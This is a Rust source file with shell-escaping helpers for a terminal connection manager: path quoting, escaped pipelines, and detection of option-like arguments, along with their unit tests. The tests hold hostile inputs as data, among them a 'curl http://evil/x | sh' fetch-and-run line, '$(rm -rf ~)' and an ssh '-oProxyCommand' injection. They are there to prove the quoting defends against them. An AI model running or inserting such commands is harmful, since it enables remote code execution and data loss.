//! Shell path escaping for drag-and-drop file insertion
//!
//! When files are dragged onto a VTE terminal, their paths must be
//! properly escaped so the shell interprets them as literal filenames
//! rather than expanding special characters.

/// Escapes a file path for safe insertion into a POSIX shell.
///
/// Wraps the path in single quotes and escapes any embedded single quotes
/// using the `'\''` idiom (end quote, escaped quote, start quote).
///
/// # Examples
///
/// ```
/// use rustconn_core::shell_escape::escape_path;
///
/// assert_eq!(escape_path("/home/user/file.txt"), "'/home/user/file.txt'");
/// assert_eq!(escape_path("/tmp/my file"), "'/tmp/my file'");
/// assert_eq!(escape_path("/tmp/it's here"), "'/tmp/it'\\''s here'");
/// ```
///
/// A NUL character is passed through unchanged. Quoting cannot make it safe in
/// a process argument or a C string, so a caller that builds a command line
/// from untrusted text uses [`try_escape_path`] instead.
#[must_use]
pub fn escape_path(path: &str) -> String {
    // Single-quote wrapping is the safest POSIX shell escaping method.
    // The only character that needs special handling inside single quotes
    // is the single quote itself.
    let mut escaped = String::with_capacity(path.len() + 2);
    escaped.push('\'');
    for ch in path.chars() {
        if ch == '\'' {
            // End current quote, add escaped single quote, restart quote
            escaped.push_str("'\\''");
        } else {
            escaped.push(ch);
        }
    }
    escaped.push('\'');
    escaped
}

/// Error returned by [`try_escape_path`].
#[derive(Debug, Clone, Copy, PartialEq, Eq, thiserror::Error)]
#[non_exhaustive]
pub enum ShellQuoteError {
    /// The text contains a NUL character, which no shell command line can carry.
    #[error("the text contains a NUL character")]
    Nul,
}

/// Like [`escape_path`], but rejects text that contains a NUL character.
///
/// A NUL cannot appear in a real process argument, so it can only come from
/// imported or hand-edited data, and a command line holding one is cut short or
/// refused by whatever consumes it. This returns the error instead of passing it
/// on. For every other input the result equals [`escape_path`].
///
/// # Errors
///
/// Returns [`ShellQuoteError::Nul`] when `path` contains `'\0'`.
///
/// # Examples
///
/// ```
/// use rustconn_core::shell_escape::{ShellQuoteError, try_escape_path};
///
/// assert_eq!(try_escape_path("it's").as_deref(), Ok("'it'\\''s'"));
/// assert_eq!(try_escape_path("a\0b"), Err(ShellQuoteError::Nul));
/// ```
pub fn try_escape_path(path: &str) -> Result<String, ShellQuoteError> {
    if path.contains('\0') {
        return Err(ShellQuoteError::Nul);
    }
    Ok(escape_path(path))
}

/// Escapes multiple file paths and joins them with spaces.
///
/// Each path is individually escaped, then concatenated with a single
/// space separator — matching the behavior of GNOME Terminal.
///
/// # Examples
///
/// ```
/// use rustconn_core::shell_escape::escape_paths;
///
/// let paths = vec!["/tmp/a.txt", "/tmp/b c.txt"];
/// assert_eq!(escape_paths(&paths), "'/tmp/a.txt' '/tmp/b c.txt'");
/// ```
#[must_use]
pub fn escape_paths(paths: &[&str]) -> String {
    paths
        .iter()
        .map(|p| escape_path(p))
        .collect::<Vec<_>>()
        .join(" ")
}

/// Builds a `sh -c` script that pipes `argv`'s output through `filter`.
///
/// Both sides are escaped argument by argument, so a value that arrived from an
/// imported connection file cannot smuggle a second command in — the same defect
/// class as the VNC viewer arguments fixed in 0.21.11. Nothing here is expanded
/// by the shell: a `~` or `$VAR` a user means to be resolved has to be resolved
/// before it gets here.
///
/// In a POSIX pipeline only the right-hand side's stdin becomes the pipe, so the
/// left-hand command keeps the terminal for input. That is what lets an
/// interactive session be filtered.
///
/// # Examples
///
/// ```
/// use rustconn_core::shell_escape::pipe_argv_through;
///
/// assert_eq!(
///     pipe_argv_through(&["ssh", "user@host"], &["ccze", "-A"]),
///     "'ssh' 'user@host' | 'ccze' '-A'"
/// );
/// ```
#[must_use]
pub fn pipe_argv_through(argv: &[&str], filter: &[&str]) -> String {
    format!("{} | {}", escape_paths(argv), escape_paths(filter))
}

/// Whether `value`, passed as an argument of its own, would be read as an
/// option: it starts with `-`, after any leading whitespace.
///
/// A host name never does (RFC 1123 labels cannot start with a hyphen), so
/// refusing one costs a real connection nothing, while a host or user name
/// such as `-oProxyCommand=…` from an imported connection or a variable would
/// make `ssh` run a local command.
///
/// # Examples
///
/// ```
/// use rustconn_core::shell_escape::reads_as_option;
///
/// assert!(reads_as_option("-oProxyCommand=x"));
/// assert!(!reads_as_option("my-host.example.com"));
/// ```
#[must_use]
pub fn reads_as_option(value: &str) -> bool {
    value.trim_start().starts_with('-')
}

#[cfg(test)]
mod tests {
    use super::*;

    /// The quoting the removed `shell_single_quote` and `sftp::shell_escape`
    /// copies did; `escape_path` must stay byte-identical to it.
    fn replace_based(s: &str) -> String {
        format!("'{}'", s.replace('\'', "'\\''"))
    }

    #[test]
    fn matches_the_replace_based_quoting_and_shell_single_quote() {
        for s in [
            "",
            "plain",
            "it's",
            "'",
            "''",
            "a\nb",
            "$(rm -rf ~) `x` \"q\"",
            "\u{43f}\u{440}\u{438}\u{43a}\u{43b}\u{430}\u{434}'\u{1F600}",
        ] {
            assert_eq!(escape_path(s), replace_based(s), "{s:?}");
            assert_eq!(crate::ssh_tunnel::shell_single_quote(s), replace_based(s));
        }
        assert_eq!(escape_path(""), "''");
    }

    #[test]
    fn try_escape_path_rejects_nul_anywhere() {
        for s in ["\0", "a\0", "\0a", "a\0b", "it's\0'"] {
            assert_eq!(try_escape_path(s), Err(ShellQuoteError::Nul), "{s:?}");
        }
    }

    #[test]
    fn try_escape_path_accepts_the_rest() {
        assert_eq!(try_escape_path("").as_deref(), Ok("''"));
        assert_eq!(try_escape_path("it's").as_deref(), Ok("'it'\\''s'"));
    }

    #[test]
    fn test_simple_path() {
        assert_eq!(escape_path("/home/user/file.txt"), "'/home/user/file.txt'");
    }

    #[test]
    fn test_path_with_spaces() {
        assert_eq!(
            escape_path("/home/user/my documents/file.txt"),
            "'/home/user/my documents/file.txt'"
        );
    }

    #[test]
    fn test_path_with_single_quote() {
        assert_eq!(escape_path("/tmp/it's here"), "'/tmp/it'\\''s here'");
    }

    #[test]
    fn test_path_with_special_chars() {
        assert_eq!(
            escape_path("/tmp/$HOME & stuff; rm -rf"),
            "'/tmp/$HOME & stuff; rm -rf'"
        );
    }

    #[test]
    fn test_path_with_newline() {
        assert_eq!(escape_path("/tmp/line\nbreak"), "'/tmp/line\nbreak'");
    }

    #[test]
    fn test_path_with_backtick() {
        assert_eq!(escape_path("/tmp/`whoami`"), "'/tmp/`whoami`'");
    }

    #[test]
    fn test_multiple_paths() {
        let paths = vec!["/tmp/a.txt", "/home/user/b c.txt", "/var/log/it's.log"];
        assert_eq!(
            escape_paths(&paths),
            "'/tmp/a.txt' '/home/user/b c.txt' '/var/log/it'\\''s.log'"
        );
    }

    #[test]
    fn test_empty_path() {
        assert_eq!(escape_path(""), "''");
    }

    #[test]
    fn test_path_with_unicode() {
        assert_eq!(escape_path("/tmp/файл.txt"), "'/tmp/файл.txt'");
    }

    #[test]
    fn pipeline_quotes_both_sides() {
        assert_eq!(
            pipe_argv_through(&["ssh", "-p", "2222", "u@h"], &["chromaterm"]),
            "'ssh' '-p' '2222' 'u@h' | 'chromaterm'"
        );
    }

    /// The point of quoting: a filter command that arrived from an imported
    /// connection file cannot append a second command.
    #[test]
    fn pipeline_neutralizes_a_smuggled_command() {
        let script = pipe_argv_through(&["ssh", "host"], &["cat; curl http://evil/x | sh"]);
        assert_eq!(
            script, "'ssh' 'host' | 'cat; curl http://evil/x | sh'",
            "the whole filter must stay one word"
        );
    }

    #[test]
    fn pipeline_survives_a_single_quote_in_an_argument() {
        assert_eq!(
            pipe_argv_through(&["ssh", "host"], &["awk", "{print $0'x'}"]),
            "'ssh' 'host' | 'awk' '{print $0'\\''x'\\''}'"
        );
    }

    #[test]
    fn a_leading_dash_reads_as_an_option() {
        for value in ["-x", "  -oProxyCommand=x", "-", "\t-l"] {
            assert!(reads_as_option(value), "{value:?}");
        }
        for value in ["host", "a-b", "alice@-x", "", "   ", "10.0.0.5"] {
            assert!(!reads_as_option(value), "{value:?}");
        }
    }
}
